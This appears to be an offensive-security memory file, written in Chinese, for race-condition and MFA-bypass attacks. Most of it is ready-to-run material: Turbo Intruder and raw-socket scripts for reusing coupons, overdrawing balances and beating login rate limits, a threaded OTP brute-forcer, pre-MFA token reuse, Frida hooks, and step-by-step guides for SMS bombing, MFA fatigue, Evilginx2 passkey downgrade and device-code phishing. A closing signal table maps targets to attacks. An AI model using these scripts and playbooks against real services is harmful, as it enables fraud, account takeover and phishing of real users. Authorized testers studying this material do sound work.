---
name: ""
metadata: 
  node_type: memory
  originSessionId: 74682b14-a20a-4700-8e68-13dde76342ed
---

# 竞态条件+MFA绕过 v1.0

## Single-Packet Attack (20-30请求一个TCP包)
```python
import socket, ssl
# HTTP/2: 一个TCP包塞20-30个请求→同时到达后端→全部通过检查
```

## Turbo Intruder模板
```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=30)
    for i in range(20): engine.queue(target.req, gate='race')
    engine.openGate('race')
```

## 场景速查
| 场景 | 并发数 | 目标 |
|------|--------|------|
| 优惠券复用 | 20 | used=0→并发全部通过 |
| 限量秒杀 | 30 | 库存检查窗口 |
| 余额并发扣 | 10 | 查询与扣减非原子 |
| 注册抢奖 | 20 | 前N名检查竞争 |

## MFA绕过5法
1. **OTP并发爆破** — 6位100万组合→50并发→5分钟
2. **旧Session复用** — 改密后旧JWT仍有效
3. **响应篡改** — mfa_required:true→false
4. **跳过步骤** — 直接访问/dashboard绕过MFA页
5. **OTP重用** — 30秒窗口同一OTP多次使用

## Single-Packet Attack 完整原理与实战

### 核心原理
```
HTTP/2多路复用 → 一个TCP包内塞20-30个请求
→ 所有请求同时到达后端 → 同时检查used=0 → 全部通过验证
→ 传统单线程用for循环一个一个发 → 有毫秒级时间差 → 竞态窗口闭合
```

### HTTP/2 Single-Packet 脚本(完整)
```python
import socket
import ssl
import http.client

# HTTP/2单包攻击 - 20个请求同时到达
def single_packet_race(host, path, num_requests=20):
    context = ssl.create_default_context()
    context.check_hostname = False
    context.verify_mode = ssl.CERT_NONE
    
    sock = socket.create_connection((host, 443), timeout=10)
    ssock = context.wrap_socket(sock, server_hostname=host)
    
    # 建立HTTP/2连接
    conn = http.client.HTTPSConnection(host, context=context)
    conn.connect()
    
    # 构造并发请求(实际使用Turbo Intruder或自定义工具)
    # 核心: 所有请求在一个TCP包内发送
    # 使用raw socket组装HTTP/2帧
    # HEADERS帧并行塞入同一TCP包
    
    # 发送所有请求
    for i in range(num_requests):
        payload = f"POST {path} HTTP/1.1\r\nHost: {host}\r\nContent-Type: application/json\r\nContent-Length: 30\r\n\r\n{{\"coupon_id\": \"RACE-001\"}}"
        ssock.send(payload.encode())
    
    # 读取所有响应
    responses = []
    for i in range(num_requests):
        resp = ssock.recv(4096)
        responses.append(resp)
    
    return responses
```

### HTTP/1.1 Last-Byte Sync 攻击
```python
# 原理: 保持所有请求的最后一个字节不发
# 后端收到不完整请求 → 不处理 → 等最后一个字节
# 全部准备好 → 同时发送最后一个字节 → 同时到达后端

def last_byte_sync(host, port, path, num_requests=10):
    sockets = []
    for i in range(num_requests):
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.connect((host, port))
        # 发送完整请求 → 最后少发1个字节
        payload = f"POST {path} HTTP/1.1\r\nHost: {host}\r\nContent-Length: 3\r\n\r\nab"  # 少发c
        sock.send(payload.encode())
        sockets.append(sock)
    
    # 同步: 同时发送最后一个字节
    import time
    # 先对齐时间
    time.sleep(0.01)
    
    # 同时发送最后一个字节
    for sock in sockets:
        sock.send(b"c")
    
    # 读取响应
    results = []
    for sock in sockets:
        results.append(sock.recv(4096))
    return results
```

## Turbo Intruder 完整脚本库

### 1. 基础Single-Packet (改进版)
```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=10,
                           engine=Engine.BURP2)  # BURP2 = HTTP/2多路复用
    
    # 20个请求同时入gate
    for i in range(20):
        engine.queue(target.req, gate='race1')
    
    # 同步释放 → 所有请求同时到达后端
    engine.openGate('race1')

def handleResponse(req, interesting):
    table.add(req)
```

### 2. Limit Overrun (优惠券超额)
```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           requestsPerConnection=100,
                           pipeline=False)
    
    # 场景: 优惠券只能使用1次 → 并发20个请求全部通过
    # 商品从$1337减免到$50以下
    for i in range(30):
        engine.queue(target.req, gate='race1')
    engine.openGate('race1')

def handleResponse(req, interesting):
    table.add(req)
    # 检查响应中price是否异常
    if 'success' in req.response or 'applied' in req.response:
        print(f"[!] 优惠券多次应用成功: {req.index}")
```

### 3. 速率限制绕过(Bypass Rate Limits)
```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=30,
                           requestsPerConnection=100,
                           pipeline=False)
    
    # 场景: 登录有5次/分钟限制 → 30个请求同时发送
    # 所有请求在速率计数器更新前到达
    for i in range(30):
        engine.queue(target.req, gate='race1')
    engine.openGate('race1')

def handleResponse(req, interesting):
    table.add(req)
    if '302' in str(req.response) or 'dashboard' in str(req.response).lower():
        print(f"[!] 速率限制绕过成功: {req.index}")
```

### 4. Multi-Endpoint Race (多端点并发)
```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=10,
                           engine=Engine.BURP2)
    
    # 场景: 支付流程中同时添加商品和确认支付
    # /api/cart/add + /api/order/confirm 在同一窗口
    engine.queue(target.req, gate='race1')  # 添加商品请求
    engine.queue(target.req2, gate='race1') # 确认支付请求
    engine.openGate('race1')

def handleResponse(req, interesting):
    table.add(req)
```

### 5. 并发竞态检测脚本
```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=5,
                           requestsPerConnection=5,
                           pipeline=False)
    
    # 第一步: 单请求基线
    engine.queue(target.req, gate='baseline')
    engine.openGate('baseline')
    
    # 第二步: 3组并发,每组逐步增加请求数
    for race_count in [5, 10, 20, 30, 50]:
        for i in range(race_count):
            engine.queue(target.req, gate=f'race_{race_count}')
        engine.openGate(f'race_{race_count}')

def handleResponse(req, interesting):
    table.add(req)
```

## 5种竞态场景详细步骤

### 场景1: 优惠券/礼品卡复用
```yaml
条件: 优惠券使用标记在数据库中是"先查后更"非原子操作

步骤:
  1. 登录账号 → 进入优惠券页面 → 抓取使用接口
  2. 分析请求: POST /api/coupon/apply
     Body: {"coupon_id": "RACE-001", "order_id": "ORDER-001"}
  3. 发送到Turbo Intruder:
     - 选择Engine.BURP2 (HTTP/2)
     - gate机制: 20个请求同时释放
  4. 检查响应:
     - 多个200/success → 优惠券被多次应用成功
     - 只有1个200 → 后端有原子操作或锁
  5. 扩大战果:
     - 从20→50→100请求逐步增加
     - 检查是否所有订单都享受折扣
  6. 漏洞确认:
     - 2个以上订单同时使用同一张优惠券
     - 或同一订单享受了多倍折扣
```

### 场景2: 限量秒杀/库存超出
```yaml
条件: 库存检查在单个请求内非原子
  先 SELECT stock > 0 → 再 UPDATE stock = stock - 1

步骤:
  1. 抓取秒杀接口: POST /api/seckill/buy
     Body: {"sku_id": "SKU-001", "qty": 1}
  2. Turbo Intruder配置:
     - 并发30请求, gate同步
     - engine = Engine.BURP2 (HTTP/2)
  3. 攻击:
     - 单包发送30请求
     - 检查库存剩余: 库存从5变成-25?
  4. 确认:
     - 库存变为负数确认竞态存在
     - 响应中多个"下单成功"
     - 数据库库存字段为负值
```

### 场景3: 余额并发扣减
```yaml
条件: 扣减操作: 先查余额>=金额 → 再扣余额
  中间有毫秒级窗口

步骤:
  1. 准备测试: 账号余额100元, 测试商品1元
  2. 抓取扣费接口: POST /api/payment/deduct
     Body: {"user_id": "UID-001", "amount": 1}
  3. Turbo Intruder:
     - 并发10请求, gate同步
     - 目标: 100元余额扣减10次1元 → 期望-90元
  4. 检查:
     - 余额变为 -90 或 >91? 竞态存在
     - 多个"支付成功"响应
  5. 扩大:
     - 尝试购买100次1元商品
     - 检查是否能无限透支
```

### 场景4: 注册抢奖/前N名
```yaml
条件: 前N名注册有奖励: 先COUNT前N → 再INSERT新用户
  并发导致COUNT返回相同值

步骤:
  1. 抓取注册接口: POST /api/user/register
     Body: {"phone": "138xxxxxx01"}
  2. 准备20个不同手机号
  3. 并发发送:
     - 20个请求gate同步发送
     - 每个请求不同手机号
  4. 检查:
     - N=10但20人都获奖 → 竞态确认
     - 检查奖励数据重复发放
```

### 场景5: 短信/邮件轰炸
```yaml
条件: 发送前验证频率: 60秒内只能发1条
  验证在秒级精度 → 毫秒级并发绕过

步骤:
  1. 抓取发送接口: POST /api/sms/send
     Body: {"phone": "138xxxxxx01"}
  2. Turbo Intruder:
     - 并发50请求
     - 所有请求在同一毫秒到达
  3. 确认:
     - 收到多条短信 → 频率限制绕过成功
     - 检查是否所有请求都返回"发送成功"
  4. 利用:
     - 短信轰炸攻击
     - 配合OTP爆破增加成功率
```

## MFA/2FA绕过8法

### 1. OTP并发爆破
```yaml
原理: OTP验证无速率限制或速率限制可绕过

步骤:
  1. 获取用户登录后的OTP验证页面
  2. 抓取OTP验证请求: POST /api/otp/verify
     Body: {"code": "1234"}
  3. 使用Turbo Intruder并发:
     - 4位OTP: 0000-9999共10000个组合
     - 并发50请求, 200个批次
     - 5分钟内跑完
  4. 进阶: 6位OTP → 100万组合
     - 并发200请求, 5000批次
     - 约30-60分钟跑完

# Python OTP爆破脚本
import requests
import concurrent.futures

def try_otp(code):
    url = "https://example.com/api/otp/verify"
    data = {"code": f"{code:04d}"}
    try:
        r = requests.post(url, data=data, allow_redirects=False, timeout=3)
        if r.status_code == 302 or "dashboard" in r.text.lower():
            return code, True
    except:
        pass
    return code, False

# 4位OTP并发爆破
with concurrent.futures.ThreadPoolExecutor(max_workers=50) as executor:
    futures = [executor.submit(try_otp, i) for i in range(10000)]
    for future in concurrent.futures.as_completed(futures):
        code, success = future.result()
        if success:
            print(f"[!] OTP Found: {code:04d}")
            break
```

### 2. 旧Session/Cookie复用
```yaml
原理: 修改密码后旧JWT/Session未失效

步骤:
  1. 登录账号 → 获取JWT Token
  2. 修改密码
  3. 使用旧JWT尝试访问受保护API:
     curl -H "Authorization: Bearer OLD_JWT" https://example.com/api/user/info
  4. 如果成功返回用户信息 → 漏洞存在
  5. 尝试:
     - 密码修改后旧Token是否立即失效?
     - MFA完成前获取的Token能否跳过MFA?
     - 登出后Session是否销毁?

exploit:
  # 步骤1: MFA前就捕获Token
  # 登录请求响应中可能已包含JWT,但mfa_required=true
  # 步骤2: 直接用这个JWT访问API
  curl -H "Authorization: Bearer $PRE_MFA_TOKEN" https://example.com/api/user/orders
  # 步骤3: 如果返回数据 → MFA被跳过
```

### 3. 响应篡改绕过
```yaml
原理: 前端MFA验证依赖后端返回的布尔值控制显示

步骤:
  1. 登录 → 抓取MFA验证请求/响应
  2. 典型响应:
     {"mfa_required": true, "step": "otp", "token": "xxx"}
  3. 篡改:
     {"mfa_required": false, "step": "complete", "token": "xxx"}
  4. 或用Chrome调试器:
     - 在MFA页面打断点
     - 修改JS变量: mfa_required=false
     - 继续执行 → 跳过MFA
  5. Objection/Frida:
     objection -g com.target.app explore
     android hooking set return_value "isMfaRequired" false
     ios hooking set return_value "isMFARequired" false

注意:
  响应篡改在纯前端MFA验证场景才有效
  后端独立验证MFA时无效
  需同时尝试篡改请求和响应
```

### 4. 直接跳过(MFA页面未保护API路由)
```yaml
原理: MFA只在登录流程中检查，没有对API路由做全局MFA检查

步骤:
  1. 登录获取基础Token(可能已包含在登录响应)
  2. 不访问MFA页面 → 直接访问目标路由:
     curl https://example.com/api/dashboard
     curl https://example.com/api/user/orders
     curl https://example.com/api/admin/settings
  3. 遍历常见跳过后路由:
     /dashboard, /home, /profile, /settings, /orders
     /api/v1/users/me, /api/v1/dashboard, /api/v2/user/info
  4. 注意: 
     - 检查302跳转目的地(可能302但在最终页面不拦截)
     - 检查API返回的JSON是否包含用户敏感数据
     - 尝试SPA路由绕过: /#/dashboard → /!/dashboard → /dashboard
```

### 5. OTP重用(同一OTP窗口多次使用)
```yaml
原理: OTP在30秒窗口内有效，服务器未标记已使用

步骤:
  1. 进行MFA验证 → 输入正确OTP → 登录成功
  2. 立即抓取该OTP
  3. 登出 → 重新登录 → 到MFA页面 → 输入同一OTP
  4. 如果再次成功 → OTP可复用
  5. 扩大:
     - 捕获一次OTP后在多个账号验证
     - 检查OTP在过期前是否可无限次使用
```

### 6. MFA疲劳攻击(MFA Fatigue)
```yaml
原理: 持续发送MFA推送通知 → 用户因烦躁而误点"批准"

工具:
  - AD / Azure AD环境中常用
  - 使用自动化脚本批量触发MFA推送

步骤:
  1. 使用已获取的密码登录
  2. 等待MFA推送通知
  3. 自动化工具持续触发MFA推送:
     - 每10秒触发一次
     - 连续1-2小时
  4. 利用人性弱点:
     - 用户感到烦躁
     - 最终可能点击"批准"以停止通知
     - 攻击者在点击瞬间立即登录

成功率: 约35-45%(企业内部)
```

### 7. 降级攻击(Downgrade Attack)
```yaml
原理: Evilginx2修改AitM页面内容 → 将"使用通行密钥登录"降级为"输入验证码"

步骤:
  1. 搭建Evilginx2反向代理
  2. 修改Phishlet → 移除FIDO2/Passkey选项
  3. 受害者看到的是降级后的登录页:
     - 只有密码+短信验证码选项
     - "通行密钥"选项被隐藏
  4. 受害者使用OTP完成认证 → Session Cookie被捕获

防御: 
  FIDO2/WebAuthn是唯一抗Evilginx2的MFA方式
  禁用所有备用MFA方式(短信/TOTP/推送)
```

### 8. 设备码钓鱼(Device Code Phishing)
```yaml
原理: 利用OAuth2 Device Authorization Grant流程
  合法流程: 用户在其他设备输入设备码完成登录

步骤:
  1. 发起Device Code请求:
     POST https://example.com/oauth/device/code
     Response: {"device_code": "xxx", "user_code": "ABCD-1234", "verification_uri": "https://microsoft.com/link"}
  2. 将user_code发送给受害者(伪装成验证码)
  3. 受害者访问verification_uri → 输入user_code → 授权
  4. 攻击者用device_code换取access_token成功
  5. MFA被完全绕过(不需OAuth规范未要求MFA)

注意:
  此方法在所有OAuth2.0服务上通用
  不需要密码,不需要MFA
  常用于Azure AD / Microsoft 365渗透
```

## 竞态条件检测方法论

### 检测清单
```yaml
1. 识别非原子操作:
   - 先查后更(SELECT→UPDATE)
   - 先验证后使用(validate→process)
   - 先计数后插入(COUNT→INSERT)
   - 先检查后扣减(balance_check→deduct)

2. 常见竞态脆弱位置:
   - 优惠券/礼品码验证
   - 秒杀/闪购/限量抢购
   - 余额扣减/转账
   - 积分/金币领取
   - 注册奖励/前N名优惠
   - 短信/邮件发送频率限制
   - 文件上传(并行覆盖写)
   - 密码修改(旧密码验证窗口)
   - 点赞/关注(数量统计)
   - 投票(单一用户多投)
   - 库存扣减

3. 目标判定:
   - 看API文档是否有"事务"描述
   - 看响应是否有时序差异(同一请求不同响应)
   - 看是否使用乐观锁(version/hash字段)
   - 看数据库是否使用唯一约束防重复

4. Turbo Intruder适用场景:
   - 所有写操作API(Create/Update/Delete)
   - 所有状态变更(used=0→1, locked=true→false)
   - 所有数字操作(余额/库存/积分/票数)
```

### 先进检测技术
```python
# 竞态自动化检测脚本
import requests
import threading
import time

class RaceDetector:
    def __init__(self, url, params, num_threads=20):
        self.url = url
        self.params = params
        self.num_threads = num_threads
        self.results = []
        self.lock = threading.Lock()
    
    def send_request(self, thread_id):
        """线程发送请求"""
        try:
            r = requests.post(self.url, json=self.params, timeout=5)
            with self.lock:
                self.results.append({
                    'thread': thread_id,
                    'status': r.status_code,
                    'body': r.text[:200],
                    'time': time.time()
                })
        except Exception as e:
            with self.lock:
                self.results.append({
                    'thread': thread_id,
                    'error': str(e)
                })
    
    def detect_race(self):
        """并发检测"""
        threads = []
        for i in range(self.num_threads):
            t = threading.Thread(target=self.send_request, args=(i,))
            threads.append(t)
            t.start()
        
        # 确保所有线程几乎同时启动
        for t in threads:
            t.join()
        
        # 分析结果
        success_count = sum(1 for r in self.results if r.get('status') == 200)
        unique_bodies = set(r.get('body', '') for r in self.results)
        
        return {
            'total_requests': len(self.results),
            'success_count': success_count,
            'unique_responses': len(unique_bodies),
            'race_confirmed': success_count > 1 and len(unique_bodies) > 1
        }

# 使用
detector = RaceDetector("https://example.com/api/coupon/apply", 
                        {"coupon": "RACE-001"})
result = detector.detect_race()
if result['race_confirmed']:
    print(f"[!] 竞态条件确认! 成功{result['success_count']}/{result['total_requests']}")
```

### Burp Suite竞态检测工具对比
```yaml
Burp Intruder:
  - 标准Intruder即使线程调高也不是并发(顺序发送)
  - 不适合竞态检测
  
Turbo Intruder (推荐):
  - 真正并发发送
  - HTTP/2 Single-Packet (Engine.BURP2)
  - gate机制同步释放
  - Jython脚本引擎灵活定制
  - BApp Store安装

Custom Script (Python/Go):
  - 更高自由度控制并发粒度
  - 可自定义Last-Byte Sync
  - 适合大量并发(100+)

HTTP/2 Raw Stream:
  - 最高精度并发
  - 自定义HTTP/2帧组装
  - 需要深度HTTP/2知识
```

## HTTP/2 Single-Packet高级技巧

```yaml
HTTP/2帧结构:
  HEADERS帧: 包含请求头+path
  DATA帧: 包含请求body
  PRIORITY帧: 控制流优先级

单包攻击核心:
  所有请求的HEADERS帧+DATA帧在同一TCP包内发送
  消除网络延迟差异

实践:
  1. 使用Turbo Intruder的Engine.BURP2模式
  2. 设置concurrentConnections=1(单连接)
  3. 使用gate同步释放所有请求
  4. 避免pipeline模式(影响并发)

优化:
  - 减少请求body体积(越小越容易同包发送)
  - 使用GET请求替代POST(无body更快)
  - 适当控制并发数(20-50最佳)
  - HTTP/2比HTTP/1.1精度高100倍
```

## 信号表
| 信号 | 动作 |
|------|------|
| 优惠券/限量 | 并发20请求 |
| MFA/OTP页面 | 旧token+篡改+跳过 |
| 支付接口 | 并发扣减+金额篡改 |
| 短信/邮件发送 | 并发50请求绕过频率限制 |
| 注册/前N名 | 并发绕过计数检查 |
| 登录速率限制 | 并发30请求绕过 |
| OTP验证 | 4位并发50线程爆破 |
| MFA跳过后直接访问API | 尝试所有路由 |
| MFA推送通知 | 疲劳攻击持续触发 |
| 发现设备码流程 | Device Code钓鱼 |
| 非原子操作 | Turbo Intruder gate检测 |
| 数字操作(余额/积分) | 并发扣减验证原子性 |
